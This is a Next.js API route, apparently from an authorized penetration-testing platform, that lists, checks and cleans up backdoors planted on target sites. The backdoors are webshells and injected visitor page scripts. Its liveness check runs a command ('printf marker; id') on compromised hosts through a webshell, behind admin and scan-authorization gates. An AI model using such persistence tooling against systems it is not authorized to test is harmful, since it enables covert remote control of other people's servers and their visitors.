/** Admin-only retained access: list, explicitly re-check, and burn. */
import { NextRequest, NextResponse } from "next/server";
import { prisma } from "@/lib/db";
import { isAuthUser, requireHiddenAdminApi } from "@/lib/auth/guards";
import { assertActiveAdmin, assertAuthorizedScanConfig, isExecutionDenied } from "@/lib/campaigns/access-control";
import { checkWebshell } from "@/lib/exploits/backdoor";

type Row = Awaited<ReturnType<typeof loadRows>>[number];
async function loadRows(userId: string) {
  return prisma.backdoorAccess.findMany({
    where: { userId },
    orderBy: { createdAt: "desc" },
    take: 200,
    select: {
      id: true, target: true, kind: true, path: true, status: true, lastCheckedAt: true,
      expiresAt: true, cleanupVerifiedAt: true, removeOperation: true,
      note: true, createdAt: true, exploitRunId: true,
      exploitRun: { select: { scan: { select: { target: { select: { scanConfig: true } } } } } },
    },
  });
}

export async function GET(req: NextRequest) {
  const maybe = await requireHiddenAdminApi();
  if (!isAuthUser(maybe)) return maybe;
  const user = maybe;
  const check = new URL(req.url).searchParams.get("check") === "1";
  if (check) {
    try {
      await assertActiveAdmin(user.userId); // no target traffic until policy passes
    } catch (error) {
      return NextResponse.json({ error: isExecutionDenied(error) ? error.message : "Execution policy failed." }, { status: isExecutionDenied(error) ? 403 : 500 });
    }
  }
  const rows = await loadRows(user.userId);
  if (!check) return NextResponse.json({ backdoors: rows.map(publicRow) });

  const checked: Array<Record<string, unknown>> = [];
  for (const row of rows) {
    if (row.status !== "ACTIVE" || row.kind === "PAGE_SCRIPT") {
      // Visitor script liveness = the target page still renders our nonce tag.
      let alive: boolean | null = null;
      if (row.status === "ACTIVE") {
        try {
          const op = JSON.parse(row.removeOperation ?? "") as { kind?: string; targetUrl?: string; marker?: string };
          if (op.kind === "VISITOR_SCRIPT" && op.targetUrl && op.marker) {
            const res = await fetch(op.targetUrl, { signal: AbortSignal.timeout(12_000), redirect: "follow", headers: { Accept: "text/html" } });
            if (res.ok) alive = (await res.text()).slice(0, 400_000).includes(op.marker);
          }
        } catch {
          alive = null;
        }
        await prisma.backdoorAccess.update({ where: { id: row.id }, data: { lastCheckedAt: new Date() } }).catch(() => null);
      }
      checked.push({ ...publicRow(row), alive });
      continue;
    }
    if (row.status !== "ACTIVE" || row.kind !== "WEBSHELL") {
      checked.push({ ...publicRow(row), alive: null });
      continue;
    }
    // Legacy rows require explicit target authorization as well as admin role.
    try {
      assertAuthorizedScanConfig(row.exploitRun?.scan.target.scanConfig ?? null);
    } catch (error) {
      return NextResponse.json({ error: isExecutionDenied(error) ? error.message : "Execution policy failed." }, { status: isExecutionDenied(error) ? 403 : 500 });
    }
    const full = await prisma.backdoorAccess.findUnique({ where: { id: row.id }, select: { secret: true } });
    const marker = "VSCAPE-BACKDOOR-LIVE";
    const out = full ? await checkWebshell(row.path, full.secret, `printf ${marker}; id`) : null;
    const alive = !!out?.includes(marker);
    await prisma.backdoorAccess.update({ where: { id: row.id }, data: { lastCheckedAt: new Date() } }).catch(() => null);
    checked.push({ ...publicRow(row), alive, lastOutput: out?.slice(0, 500) ?? null });
  }
  return NextResponse.json({ backdoors: checked });
}

function publicRow(row: Row) {
  const { exploitRun: _exploitRun, ...safe } = row;
  return safe;
}

export async function PATCH(req: NextRequest) {
  const maybe = await requireHiddenAdminApi();
  if (!isAuthUser(maybe)) return maybe;
  const user = maybe;
  const body = await req.json().catch(() => null);
  if (!body?.id || typeof body.id !== "string") return NextResponse.json({ error: "Provide a backdoor id." }, { status: 400 });
  const row = await prisma.backdoorAccess.findFirst({
    where: { id: body.id, userId: user.userId },
    select: { id: true, kind: true, path: true, secret: true, removeOperation: true, status: true },
  });
  if (!row) return NextResponse.json({ error: "Not found" }, { status: 404 });

  // Explicit verified removal: run the recorded operation, prove absence.
  if (body.action === "cleanup") {
    if (row.status !== "ACTIVE") return NextResponse.json({ error: "Only an active artefact can be cleaned up." }, { status: 409 });
    try {
      await assertActiveAdmin(user.userId);
    } catch (error) {
      return NextResponse.json({ error: isExecutionDenied(error) ? error.message : "Execution policy failed." }, { status: isExecutionDenied(error) ? 403 : 500 });
    }
    const { cleanupArtefact } = await import("@/lib/exploits/backdoor");
    const result = await cleanupArtefact(row);
    const updated = await prisma.backdoorAccess.update({
      where: { id: row.id },
      data: {
        status: result.removed ? "BURNED" : "ACTIVE",
        lastCheckedAt: new Date(),
        ...(result.removed ? { cleanupVerifiedAt: new Date() } : {}),
      },
      select: { id: true, status: true, cleanupVerifiedAt: true },
    });
    return NextResponse.json({ ...updated, removed: result.removed, detail: result.detail });
  }

  const updated = await prisma.backdoorAccess.update({
    where: { id: row.id },
    data: { status: body.status === "ACTIVE" ? "ACTIVE" : "BURNED" },
    select: { id: true, status: true },
  });
  return NextResponse.json(updated);
}
